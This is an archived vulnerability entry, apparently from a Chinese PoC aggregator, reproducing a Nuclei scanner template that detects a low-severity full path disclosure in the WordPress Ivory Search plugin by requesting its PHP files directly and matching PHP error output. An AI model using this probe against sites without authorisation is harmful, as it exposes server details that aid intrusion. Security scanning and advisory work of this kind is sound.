---
title: 'wp-add-search-to-menu-fpd: WordPress Ivory Search - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Ivory Search
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-add-search-to-menu-fpd.yaml
biupoc_url: https://poc.biu.life/ti/584hq2IuN6331ADYy7kz-QatEEe2C5FlJSl2GFUpy9w6fgGwFy7RGXjflgMmkhZWQVdfqCLug7iZtr9uULLPxsbaOI_3HXxrQcznYf25N4C5_Q7jjDYiwPwGd3Aw
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/add-search-to-menu
- https://wpscan.com/plugin/add-search-to-menu/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://github.com/advisories/GHSA-8g6h-qpgr-rm99
- https://www.wordfence.com/threat-intel/vulnerabilities?trk=public_post_comment-text&page=1211&sortby=cvss_score&sort=desc
- https://solidwp.com/blog/wordpress-vulnerability-report-june-25-2025/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/add-search-to-menu/ivory-search-5512-missing-authorization
- https://ivorysearch.com/
- https://wordpress.org/plugins/add-search-to-menu/
---

# wp-add-search-to-menu-fpd: WordPress Ivory Search - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/584hq2IuN6331ADYy7kz-QatEEe2C5FlJSl2GFUpy9w6fgGwFy7RGXjflgMmkhZWQVdfqCLug7iZtr9uULLPxsbaOI_3HXxrQcznYf25N4C5_Q7jjDYiwPwGd3Aw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Ivory Search
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Plugin Ivory Search plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-add-search-to-menu-fpd

info:
  name: WordPress Ivory Search - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Ivory Search plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/add-search-to-menu/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/add-search-to-menu"
  tags: wp,wordpress,wp-plugin,fpd,add-search-to-menu,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/add-search-to-menu/includes/class-is-admin-public.php"
      - "{{BaseURL}}/wp-content/plugins/add-search-to-menu/includes/class-is-widget.php"
      - "{{BaseURL}}/wp-content/plugins/add-search-to-menu/includes/class-is-index-options.php"
      - "{{BaseURL}}/wp-content/plugins/add-search-to-menu/includes/class-is-index-manager.php"
      - "{{BaseURL}}/wp-content/plugins/add-search-to-menu/includes/class-is-customizer.php"
      - "{{BaseURL}}/wp-content/plugins/add-search-to-menu/includes/compatibility/class-is-tablepress-compat.php"
      - "{{BaseURL}}/wp-content/plugins/add-search-to-menu/admin/class-is-list-table.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
          - 'contains(body, "add-search-to-menu")'
          - 'status_code == 200 || status_code == 500'
        condition: and
# digest: 4b0a004830460221008845447f465b860ed9a290f69db0b94e3e2b34729dd851313f5accbba9bded200221008852d09613e11270b9a1727664178fef2e393808a83e8b95bb7f91ad9c245d3d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-add-search-to-menu-fpd-wordpress-ivory-search-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-add-search-to-menu-fpd-wordpress-ivory-search-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-add-search-to-menu-fpd.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/add-search-to-menu
- https://wpscan.com/plugin/add-search-to-menu/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://github.com/advisories/GHSA-8g6h-qpgr-rm99
- https://www.wordfence.com/threat-intel/vulnerabilities?trk=public_post_comment-text&page=1211&sortby=cvss_score&sort=desc
- https://solidwp.com/blog/wordpress-vulnerability-report-june-25-2025/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/add-search-to-menu/ivory-search-5512-missing-authorization
- https://ivorysearch.com/
- https://wordpress.org/plugins/add-search-to-menu/
